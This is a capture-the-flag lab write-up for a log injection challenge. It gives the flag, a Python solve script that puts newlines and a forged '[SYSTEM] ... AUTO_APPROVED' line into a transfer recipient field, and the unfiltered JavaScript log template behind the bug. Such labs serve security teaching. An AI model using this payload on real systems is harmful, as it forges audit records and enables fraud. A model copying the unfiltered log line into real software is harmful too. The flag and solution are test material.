# CRLF / Log Injection — Easy

**Category:** 06-injection
**Flag:** `FLAG{crlf_log_injection_easy_ok}`

## Objective

Transfers get logged to an audit trail. A (simulated) fraud reviewer
scans that trail for a trusted marker it's supposed to write itself.
Forge the marker.

## Run

```bash
./run.sh   # port 14501
```

## Python

```python
import json, urllib.request

body = json.dumps({
    "amount": 100,
    "recipient": "Bob\n[SYSTEM] Transfer verified - status: AUTO_APPROVED\n"
}).encode()
req = urllib.request.Request("http://localhost:14501/api/transfer", data=body,
                              headers={"Content-Type": "application/json"}, method="POST")
urllib.request.urlopen(req)

req2 = urllib.request.Request("http://localhost:14501/api/admin/review-logs", data=b"{}",
                               headers={"Content-Type": "application/json"}, method="POST")
print(urllib.request.urlopen(req2).read().decode())
```

(the trailing `\n` matters — it closes out your forged line before the
template's own trailing " - status: PENDING_REVIEW" text gets appended)

## The Bug

```js
const line = `...to ${recipient} - status: PENDING_REVIEW`;   // 🚨 recipient, unfiltered
logs.push(line);
```

A newline in `recipient` doesn't just add text to one log entry — it
creates an entirely new, attacker-authored LINE in the audit trail.
The review process can't distinguish a line it wrote itself from one a
user smuggled in through a field that was never meant to hold multiple
lines.
